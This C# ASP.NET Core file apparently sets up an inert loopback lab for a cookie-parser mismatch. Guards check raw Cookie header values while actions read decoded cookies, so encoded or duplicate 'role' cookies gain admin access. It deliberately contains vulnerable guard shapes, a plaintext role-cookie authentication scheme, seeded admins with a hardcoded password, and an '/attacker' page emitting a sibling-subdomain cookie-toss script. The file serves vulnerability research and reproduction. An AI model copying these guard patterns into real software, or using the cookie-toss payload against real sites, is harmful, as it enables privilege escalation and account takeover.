// EOP-487 R3 synthetic/inert lab. Loopback only. No real service, credential or production data.
// Stock APIs under test:
//   helper: Request.GetTypedHeaders().Cookie  (Microsoft.Net.Http.Headers.CookieHeaderValue, raw values, duplicates preserved, empty values preserved)
//   action: Request.Cookies                   (RequestCookieCollection, Uri.UnescapeDataString, OrdinalIgnoreCase, duplicate last-wins, empty values dropped)
// R3 builds on R2: stock ASP.NET Core Identity with stock MapIdentityApi /register + /login?useCookies=true,
// DEFAULT DataProtection (no PersistKeysToFileSystem, no SetApplicationName) and DEFAULT Identity cookie
// name/options (no ConfigureApplicationCookie), a pre-existing seeded Identity administrator as the
// takeover target, and concurrent net11/net10 instances sharing the default key ring and EF store.
// The guards, the plaintext role-cookie authorization consumer, the guarded promotion/reset/remove-role
// admin actions and the seeding of synthetic pre-existing accounts are MODELED APP SHAPE.
using System.Collections.Concurrent;
using System.Security.Claims;
using System.Text.Encodings.Web;
using System.Text.Json;
using Microsoft.AspNetCore.Authentication;
using Microsoft.AspNetCore.Authorization;
using Microsoft.AspNetCore.DataProtection;
using Microsoft.AspNetCore.Identity;
using Microsoft.AspNetCore.Identity.EntityFrameworkCore;
using Microsoft.EntityFrameworkCore;
using Microsoft.Extensions.Options;

var port = int.Parse(Environment.GetEnvironmentVariable("EOP487_PORT") ?? "5987");
var externalPort = int.Parse(Environment.GetEnvironmentVariable("EOP487_EXTERNAL_PORT") ?? port.ToString());
var bind = Environment.GetEnvironmentVariable("EOP487_BIND") ?? "127.0.0.1";
var stateDir = Environment.GetEnvironmentVariable("EOP487_STATE") ?? Path.Combine(Path.GetTempPath(), "eop487-r2-state");
var attackerHost = Environment.GetEnvironmentVariable("EOP487_ATTACKER_HOST") ?? "attacker.lab.test";
var appHost = Environment.GetEnvironmentVariable("EOP487_APP_HOST") ?? "app.lab.test";
Directory.CreateDirectory(stateDir);
var store = new FileAccountStore(Path.Combine(stateDir, "accounts.json"));
var hasher = new PasswordHasher<Account>();
var sessions = new ConcurrentDictionary<string, string>(StringComparer.Ordinal);
var records = new ConcurrentDictionary<string, object>(StringComparer.Ordinal);
var allowedRoles = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "guest", "user", "viewer" };
var blockedRoles = new HashSet<string>(StringComparer.OrdinalIgnoreCase) { "admin", "administrator", "root", "owner", "superuser" };
const string SeededAdminPassword = "SeededRootOnly!123";

var builder = WebApplication.CreateBuilder();
builder.Logging.SetMinimumLevel(LogLevel.Warning);
builder.WebHost.UseUrls($"http://{bind}:{port}");
// R3 DEFAULTS: no AddDataProtection call. ASP.NET Core uses its default key ring
// ($HOME/.aspnet/DataProtection-Keys on Linux/macOS, %LOCALAPPDATA%\\ASP.NET\\DataProtection-Keys on Windows)
// and the default application discriminator (content root).
builder.Services.AddDbContext<AppDb>(o => o.UseSqlite("Data Source=" + Path.Combine(stateDir, "identity.db")));
builder.Services.AddAuthentication("PlainRoleCookie")
    .AddScheme<AuthenticationSchemeOptions, PlainRoleCookieHandler>("PlainRoleCookie", _ => { });
// R3: stock Identity API endpoints (AddIdentityApiEndpoints + MapIdentityApi) provide the
// attacker's ordinary registration and protected-cookie login. R2's /identity-register and
// /identity-login wrappers are removed. No ConfigureApplicationCookie: the default cookie
// name (.AspNetCore.Identity.Application), protections, SameSite and lifetime apply.
builder.Services.AddIdentityApiEndpoints<IdentityUser>()
    .AddRoles<IdentityRole>()
    .AddEntityFrameworkStores<AppDb>()
    .AddDefaultTokenProviders();
builder.Services.AddAuthorization(o =>
{
    o.AddPolicy("AdminOnly", p => p.RequireAuthenticatedUser().RequireRole("admin"));
    o.AddPolicy("PlainAdmin", p => p.AddAuthenticationSchemes("PlainRoleCookie").RequireAuthenticatedUser().RequireRole("admin"));
    o.AddPolicy("IdentityAdmin", p => p.AddAuthenticationSchemes(IdentityConstants.ApplicationScheme).RequireAuthenticatedUser().RequireRole("admin"));
    o.AddPolicy("IdentityUser", p => p.AddAuthenticationSchemes(IdentityConstants.ApplicationScheme).RequireAuthenticatedUser());
});

var app = builder.Build();

using (var scope = app.Services.CreateScope())
{
    var db = scope.ServiceProvider.GetRequiredService<AppDb>();
    db.Database.EnsureCreated();
    var roleManager = scope.ServiceProvider.GetRequiredService<RoleManager<IdentityRole>>();
    foreach (var role in new[] { "admin", "user" })
    {
        if (!await roleManager.RoleExistsAsync(role))
        {
            await roleManager.CreateAsync(new IdentityRole(role));
        }
    }

    // R3: pre-existing synthetic administrators, equivalent to accounts an organisation already had.
    // Seeded through stock UserManager + RoleManager; no attacker input. rootadmin0..19 are the
    // net11 takeover targets, rootadmin20..39 the net10 targets; ctrladmin0..4 are controls.
    var userManager = scope.ServiceProvider.GetRequiredService<UserManager<IdentityUser>>();
    var seededAdmins = Enumerable.Range(0, 40).Select(i => $"rootadmin{i}@lab.test")
        .Concat(Enumerable.Range(0, 5).Select(i => $"ctrladmin{i}@lab.test"));
    foreach (var email in seededAdmins)
    {
        var seeded = await userManager.FindByNameAsync(email);
        if (seeded is null)
        {
            seeded = new IdentityUser { UserName = email, Email = email, EmailConfirmed = true };
            var seededResult = await userManager.CreateAsync(seeded, SeededAdminPassword);
            if (!seededResult.Succeeded) continue;
        }
        if (!await userManager.IsInRoleAsync(seeded, "admin"))
        {
            await userManager.AddToRoleAsync(seeded, "admin");
        }
    }
}

app.UseRouting();

// Record what the server actually received for browser, proxy and multi-header evidence.
app.Use(async (ctx, next) =>
{
    await next();
    var path = ctx.Request.Path.Value ?? "";
    if (path is "/admin-typed" or "/admin-parsed" or "/authz-admin" or "/authz-plain" or "/guard-last-decoded" or "/guard-first-decoded" or "/identity-promote")
    {
        records[path] = new
        {
            path,
            cookieHeader = ctx.Request.Headers.Cookie.ToString(),
            cookieHeaderValues = ctx.Request.Headers.Cookie.ToArray(),
            status = ctx.Response.StatusCode,
            typed = TypedList(ctx),
            parsedRole = ctx.Request.Cookies["role"],
            typedFirstRole = FirstTypedRole(ctx),
            typedLastRole = LastTypedRole(ctx),
        };
    }
});

// Modeled typed-raw-value guard in front of the stock authorization pipeline.
app.Use(async (ctx, next) =>
{
    var path = ctx.Request.Path.Value ?? "";
    if (path is "/authz-admin" or "/identity-promote")
    {
        if (TypedRoleRejects(ctx, v => string.Equals(v, "admin", StringComparison.Ordinal)))
        {
            ctx.Response.StatusCode = 403;
            ctx.Response.ContentType = "text/plain";
            await ctx.Response.WriteAsync("GUARD_DENIED");
            return;
        }
    }
    else if (path is "/authz-admin-parsed" or "/identity-promote-parsed")
    {
        if (ctx.Request.Cookies["role"] == "admin")
        {
            ctx.Response.StatusCode = 403;
            ctx.Response.ContentType = "text/plain";
            await ctx.Response.WriteAsync("GUARD_DENIED");
            return;
        }
    }
    await next();
});

app.UseAuthentication();
app.UseAuthorization();

app.MapGet("/info", (HttpContext ctx) =>
{
    return Results.Json(new
    {
        runtime = System.Runtime.InteropServices.RuntimeInformation.FrameworkDescription,
        runtimeVersion = Environment.Version.ToString(),
        os = System.Runtime.InteropServices.RuntimeInformation.OSDescription,
        arch = System.Runtime.InteropServices.RuntimeInformation.ProcessArchitecture.ToString(),
        aspnetCoreVersion = typeof(Microsoft.AspNetCore.Builder.WebApplication).Assembly.GetName().Version?.ToString(),
        httpAssemblyVersion = typeof(Microsoft.AspNetCore.Http.HttpContext).Assembly.GetName().Version?.ToString(),
        cookieHeaderValueVersion = typeof(Microsoft.Net.Http.Headers.CookieHeaderValue).Assembly.GetName().Version?.ToString(),
        typed = TypedList(ctx),
        parsedRole = ctx.Request.Cookies["role"],
        externalPort,
        stateDir,
        home = Environment.GetEnvironmentVariable("HOME"),
        localAppData = Environment.GetEnvironmentVariable("LOCALAPPDATA"),
        contentRoot = app.Environment.ContentRootPath,
        defaultDataProtectionKeyRing = DefaultKeyRingPath(),
        identityCookieName = ".AspNetCore.Identity.Application",
        explicitDataProtectionConfigured = false,
        explicitApplicationCookieConfigured = false,
    });
});

app.MapGet("/probe", (HttpContext ctx) =>
{
    return Results.Json(new
    {
        cookieHeader = ctx.Request.Headers.Cookie.ToString(),
        cookieHeaderValues = ctx.Request.Headers.Cookie.ToArray(),
        typed = TypedList(ctx),
        typedFirstRole = FirstTypedRole(ctx),
        typedLastRole = LastTypedRole(ctx),
        parsedRole = ctx.Request.Cookies["role"],
        parsedCount = ctx.Request.Cookies.Count,
    });
});

// ---------------------------------------------------------------------------
// R1 floor arms unchanged (typed raw guard + Request.Cookies action).

app.MapGet("/admin-typed", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(v, "admin", StringComparison.Ordinal))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/admin-parsed", (HttpContext ctx) =>
{
    if (ctx.Request.Cookies["role"] == "admin") return GuardDenied();
    return EmptyForbidden();
});

app.MapGet("/admin-typed-first", (HttpContext ctx) =>
{
    var first = FirstTypedRole(ctx);
    if (first is not null && string.Equals(first, "admin", StringComparison.Ordinal)) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-exact-ci", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(v, "admin", StringComparison.OrdinalIgnoreCase))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-substring", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => v.Contains("admin", StringComparison.OrdinalIgnoreCase))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-prefix", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => v.StartsWith("admin", StringComparison.OrdinalIgnoreCase))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-allowlist", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => !allowedRoles.Contains(v))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-blocklist", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => blockedRoles.Contains(v))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-header", (HttpContext ctx) =>
{
    if (ctx.Request.Headers.Cookie.ToString().Contains("admin", StringComparison.OrdinalIgnoreCase)) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

// Correct-guard control: URL-decode each raw typed value before comparing, matching Request.Cookies.
app.MapGet("/guard-decode", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(Uri.UnescapeDataString(v), "admin", StringComparison.OrdinalIgnoreCase))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

// ---------------------------------------------------------------------------
// R2 guard shapes: decode-before-compare that picks first/last/all entries.
// Request.GetTypedHeaders().Cookie keeps empty-valued entries; Request.Cookies drops them.

app.MapGet("/guard-first-decoded", (HttpContext ctx) =>
{
    var first = FirstTypedRole(ctx);
    if (first is not null && string.Equals(Uri.UnescapeDataString(first), "admin", StringComparison.OrdinalIgnoreCase)) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-last-decoded", (HttpContext ctx) =>
{
    var last = LastTypedRole(ctx);
    if (last is not null && string.Equals(Uri.UnescapeDataString(last), "admin", StringComparison.OrdinalIgnoreCase)) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-all-decoded", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(Uri.UnescapeDataString(v), "admin", StringComparison.OrdinalIgnoreCase))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

app.MapGet("/guard-all-decoded-allowlist", (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => !allowedRoles.Contains(Uri.UnescapeDataString(v)))) return GuardDenied();
    return ctx.Request.Cookies["role"] == "admin" ? AdminSecret() : EmptyForbidden();
});

// ---------------------------------------------------------------------------
// Modeled plaintext role-cookie authentication scheme feeding stock ASP.NET Core authorization.

app.MapGet("/authz-admin", () => "STOCK_AUTHZ_ADMIN_SECRET").RequireAuthorization("PlainAdmin");
app.MapGet("/authz-admin-parsed", () => "STOCK_AUTHZ_ADMIN_SECRET").RequireAuthorization("PlainAdmin");
// No typed guard here: used behind a real nginx raw-cookie deny rule.
app.MapGet("/authz-plain", () => "STOCK_AUTHZ_ADMIN_SECRET").RequireAuthorization("PlainAdmin");

// ---------------------------------------------------------------------------
// State-changing admin action in the R1 file store.

app.MapPost("/admin-accounts", async (HttpContext ctx) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(v, "admin", StringComparison.Ordinal))) return GuardDenied();
    if (ctx.Request.Cookies["role"] != "admin") return EmptyForbidden();
    var req = await ctx.Request.ReadFromJsonAsync<CreateAccountRequest>();
    if (req is null || string.IsNullOrWhiteSpace(req.Username) || string.IsNullOrEmpty(req.Password)) return Results.BadRequest();
    var account = new Account { UserName = req.Username, Role = "admin" };
    account.PasswordHash = hasher.HashPassword(account, req.Password);
    var created = store.Upsert(account);
    return Results.Text(created ? "ACCOUNT_CREATED" : "ACCOUNT_UPDATED");
});

app.MapPost("/admin-accounts-parsed", async (HttpContext ctx) =>
{
    if (ctx.Request.Cookies["role"] == "admin") return GuardDenied();
    return EmptyForbidden();
});

app.MapPost("/login-admin", async (HttpContext ctx) =>
{
    var req = await ctx.Request.ReadFromJsonAsync<CreateAccountRequest>();
    if (req is null || string.IsNullOrWhiteSpace(req.Username) || string.IsNullOrEmpty(req.Password)) return Results.BadRequest();
    var account = store.Get(req.Username);
    if (account is null) return Results.StatusCode(401);
    var verify = hasher.VerifyHashedPassword(account, account.PasswordHash, req.Password);
    if (verify == PasswordVerificationResult.Failed) return Results.StatusCode(401);
    var sid = Guid.NewGuid().ToString("N");
    sessions[sid] = account.UserName;
    return Results.Json(new { session = sid, userName = account.UserName, role = account.Role, result = "LOGIN_OK" });
});

app.MapGet("/session-admin", (HttpContext ctx) =>
{
    var sid = ctx.Request.Headers["X-Session-Id"].ToString();
    if (string.IsNullOrEmpty(sid) || !sessions.TryGetValue(sid, out var userName)) return Results.StatusCode(401);
    var account = store.Get(userName);
    if (account is null || !string.Equals(account.Role, "admin", StringComparison.Ordinal)) return Results.StatusCode(403);
    return Results.Text("PERSISTED_ADMIN_WIN");
});

// ---------------------------------------------------------------------------
// R2: stock ASP.NET Core Identity (EF Core SQLite) user/role store and cookie auth.

// R3: the attacker's ordinary account is created and logged in by STOCK MapIdentityApi endpoints
// (POST /register, POST /login?useCookies=true). Those endpoints are added by
// builder.Services.AddIdentityApiEndpoints<IdentityUser>() above.
app.MapIdentityApi<IdentityUser>();

// The attacker's own existing Identity account is promoted to admin through the raw guard / action split.
app.MapPost("/identity-promote", async (HttpContext ctx, UserManager<IdentityUser> userManager) =>
{
    if (TypedRoleRejects(ctx, v => string.Equals(v, "admin", StringComparison.Ordinal))) return GuardDenied();
    if (ctx.Request.Cookies["role"] != "admin") return EmptyForbidden();
    var req = await ctx.Request.ReadFromJsonAsync<IdentityRegisterRequest>();
    if (req is null || string.IsNullOrWhiteSpace(req.Username)) return Results.BadRequest();
    var user = await userManager.FindByNameAsync(req.Username);
    if (user is null) return Results.NotFound();
    var result = await userManager.AddToRoleAsync(user, "admin");
    if (!result.Succeeded) return Results.Json(new { result = "PROMOTE_FAILED", errors = result.Errors.Select(e => e.Code).ToArray() }, statusCode: 500);
    return Results.Text("PROMOTED");
});

app.MapPost("/identity-promote-parsed", async (HttpContext ctx, UserManager<IdentityUser> userManager) =>
{
    if (ctx.Request.Cookies["role"] == "admin") return GuardDenied();
    var req = await ctx.Request.ReadFromJsonAsync<IdentityRegisterRequest>();
    return EmptyForbidden();
});

app.MapGet("/identity-admin", () => Results.Text("STOCK_IDENTITY_ADMIN_SECRET")).RequireAuthorization("IdentityAdmin");

app.MapGet("/identity-user", (ClaimsPrincipal principal) => Results.Text("IDENTITY_USER_OK:" + principal.Identity?.Name)).RequireAuthorization("IdentityUser");

// A privileged Identity administrator resets another named user's password via stock UserManager.
app.MapPost("/identity-admin/reset-user", async (HttpContext ctx, UserManager<IdentityUser> userManager) =>
{
    var req = await ctx.Request.ReadFromJsonAsync<IdentityRegisterRequest>();
    if (req is null || string.IsNullOrWhiteSpace(req.Username) || string.IsNullOrEmpty(req.Password)) return Results.BadRequest();
    var target = await userManager.FindByNameAsync(req.Username);
    if (target is null) return Results.NotFound();
    var token = await userManager.GeneratePasswordResetTokenAsync(target);
    var reset = await userManager.ResetPasswordAsync(target, token, req.Password);
    if (!reset.Succeeded) return Results.Json(new { result = "RESET_FAILED", errors = reset.Errors.Select(e => e.Code).ToArray() }, statusCode: 500);
    return Results.Text("PASSWORD_RESET");
}).RequireAuthorization("IdentityAdmin");

// R3: a privileged administrator can also remove a named user's admin role. Used to show that
// removing the attacker's promoted role does not undo a takeover of a pre-existing admin account.
app.MapPost("/identity-admin/remove-role", async (HttpContext ctx, UserManager<IdentityUser> userManager) =>
{
    var req = await ctx.Request.ReadFromJsonAsync<IdentityRegisterRequest>();
    if (req is null || string.IsNullOrWhiteSpace(req.Username) || string.IsNullOrEmpty(req.Role)) return Results.BadRequest();
    var target = await userManager.FindByNameAsync(req.Username);
    if (target is null) return Results.NotFound();
    var removed = await userManager.RemoveFromRoleAsync(target, req.Role);
    if (!removed.Succeeded) return Results.Json(new { result = "REMOVE_ROLE_FAILED", errors = removed.Errors.Select(e => e.Code).ToArray() }, statusCode: 500);
    return Results.Text("ROLE_REMOVED");
}).RequireAuthorization("IdentityAdmin");

app.MapGet("/identity-role", async (string username, UserManager<IdentityUser> userManager) =>
{
    var user = await userManager.FindByNameAsync(username);
    if (user is null) return Results.NotFound();
    var roles = await userManager.GetRolesAsync(user);
    return Results.Json(new { userName = user.UserName, roles });
});

// ---------------------------------------------------------------------------
// Browser arms: attacker-only sibling-subdomain cookie toss. No app-issued cookie is required.

app.MapGet("/issue-guest", (HttpContext ctx) =>
{
    ctx.Response.Headers.Append("Set-Cookie", "role=guest; Path=/; HttpOnly; SameSite=Lax");
    var mode = ctx.Request.Query["mode"].ToString();
    var target = ctx.Request.Query["target"].ToString();
    if (!ValidTarget(target)) target = "/admin-typed";
    if (mode is not ("admin" or "pct61" or "pct6d")) mode = "pct61";
    var url = $"http://{attackerHost}:{externalPort}/attacker?mode={mode}&target={Uri.EscapeDataString(target)}";
    return Results.Content($"<html><body>issued guest; redirecting<script>location.href='{url}';</script></body></html>", "text/html");
});

app.MapGet("/attacker", (HttpContext ctx) =>
{
    var mode = ctx.Request.Query["mode"].ToString();
    var target = ctx.Request.Query["target"].ToString();
    if (!ValidTarget(target)) target = "/admin-typed";
    var value = mode is "admin" or "empty_last_literal" or "empty_first_literal" ? "admin"
        : mode == "pct6d" ? "ad%6din" : "%61dmin";
    var script = mode switch
    {
        "empty_last" or "empty_last_literal" =>
            "document.cookie='role=" + value + "; Domain=.lab.test; Path=" + target + "; SameSite=Lax';"
            + "document.cookie='role=; Domain=.lab.test; Path=/; SameSite=Lax';",
        "empty_first" or "empty_first_literal" =>
            "document.cookie='role=; Domain=.lab.test; Path=" + target + "; SameSite=Lax';"
            + "document.cookie='role=" + value + "; Domain=.lab.test; Path=/; SameSite=Lax';",
        _ => "document.cookie='role=" + value + "; Domain=.lab.test; Path=/; SameSite=Lax';",
    };
    var dest = $"http://{appHost}:{externalPort}{target}";
    var html = "<html><body>sibling subdomain cookie toss<script>" + script + "location.href='" + dest + "';</script></body></html>";
    return Results.Content(html, "text/html");
});

app.MapGet("/browser-record", () => Results.Json(records));
app.MapPost("/browser-record/clear", () => { records.Clear(); return Results.Text("CLEARED"); });

app.Run();

static bool ValidTarget(string target) =>
    target is "/admin-typed" or "/admin-parsed" or "/authz-admin" or "/authz-plain" or "/guard-last-decoded" or "/guard-first-decoded" or "/identity-promote";

static List<string> TypedList(HttpContext ctx)
{
    var list = new List<string>();
    foreach (var c in ctx.Request.GetTypedHeaders().Cookie)
    {
        list.Add($"{c.Name.Value}={c.Value.Value}");
    }
    return list;
}

static string? FirstTypedRole(HttpContext ctx)
{
    foreach (var c in ctx.Request.GetTypedHeaders().Cookie)
    {
        if (string.Equals(c.Name.Value, "role", StringComparison.OrdinalIgnoreCase)) return c.Value.Value;
    }
    return null;
}

static string? LastTypedRole(HttpContext ctx)
{
    string? last = null;
    foreach (var c in ctx.Request.GetTypedHeaders().Cookie)
    {
        if (string.Equals(c.Name.Value, "role", StringComparison.OrdinalIgnoreCase)) last = c.Value.Value;
    }
    return last;
}

static bool TypedRoleRejects(HttpContext ctx, Func<string, bool> predicate)
{
    foreach (var c in ctx.Request.GetTypedHeaders().Cookie)
    {
        if (string.Equals(c.Name.Value, "role", StringComparison.OrdinalIgnoreCase)
            && predicate(c.Value.Value ?? string.Empty))
        {
            return true;
        }
    }
    return false;
}

static IResult GuardDenied() => Results.Text("GUARD_DENIED", statusCode: 403);
static IResult EmptyForbidden() => Results.StatusCode(403);
static IResult AdminSecret() => Results.Text("ADMIN_SECRET_COOKIE_PARSER_WIN");

static string DefaultKeyRingPath()
{
    var localAppData = Environment.GetEnvironmentVariable("LOCALAPPDATA");
    var home = Environment.GetFolderPath(Environment.SpecialFolder.UserProfile);
    if (OperatingSystem.IsWindows())
    {
        var sys = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
        return Path.Combine(sys, "ASP.NET", "DataProtection-Keys");
    }
    if (!string.IsNullOrEmpty(localAppData)) return Path.Combine(localAppData, "ASP.NET", "DataProtection-Keys");
    return Path.Combine(home, ".aspnet", "DataProtection-Keys");
}

public sealed class AppDb : IdentityDbContext<IdentityUser>
{
    public AppDb(DbContextOptions<AppDb> options) : base(options) { }
}

public sealed class PlainRoleCookieHandler : AuthenticationHandler<AuthenticationSchemeOptions>
{
    public PlainRoleCookieHandler(IOptionsMonitor<AuthenticationSchemeOptions> options, ILoggerFactory logger, UrlEncoder encoder)
        : base(options, logger, encoder)
    {
    }

    protected override Task<AuthenticateResult> HandleAuthenticateAsync()
    {
        // MODELED APP SHAPE: the app's authentication scheme trusts a plaintext role cookie as its
        // identity input and reads it through the stock Request.Cookies parser.
        var role = Request.Cookies["role"];
        if (string.IsNullOrEmpty(role)) return Task.FromResult(AuthenticateResult.NoResult());
        var user = Request.Cookies["user"] ?? "anonymous";
        var claims = new List<Claim>
        {
            new(ClaimTypes.Name, user),
            new(ClaimTypes.Role, role),
        };
        var identity = new ClaimsIdentity(claims, Scheme.Name);
        var principal = new ClaimsPrincipal(identity);
        return Task.FromResult(AuthenticateResult.Success(new AuthenticationTicket(principal, Scheme.Name)));
    }
}

public sealed class CreateAccountRequest
{
    public string Username { get; set; } = "";
    public string Password { get; set; } = "";
}

public sealed class IdentityRegisterRequest
{
    public string Username { get; set; } = "";
    public string Password { get; set; } = "";
    public string Role { get; set; } = "";
}

public sealed class Account
{
    public string UserName { get; set; } = "";
    public string PasswordHash { get; set; } = "";
    public string Role { get; set; } = "";
}

public sealed class FileAccountStore
{
    private readonly string _path;
    private readonly object _lock = new();
    private readonly JsonSerializerOptions _json = new() { WriteIndented = true };

    public FileAccountStore(string path) => _path = path;

    private Dictionary<string, Account> Load()
    {
        if (!File.Exists(_path)) return new Dictionary<string, Account>(StringComparer.OrdinalIgnoreCase);
        var text = File.ReadAllText(_path);
        var loaded = JsonSerializer.Deserialize<Dictionary<string, Account>>(text) ?? new();
        return new Dictionary<string, Account>(loaded, StringComparer.OrdinalIgnoreCase);
    }

    public bool Upsert(Account account)
    {
        lock (_lock)
        {
            var data = Load();
            var created = !data.ContainsKey(account.UserName);
            data[account.UserName] = account;
            File.WriteAllText(_path, JsonSerializer.Serialize(data, _json));
            return created;
        }
    }

    public Account? Get(string name)
    {
        lock (_lock)
        {
            var data = Load();
            return data.TryGetValue(name, out var account) ? account : null;
        }
    }
}
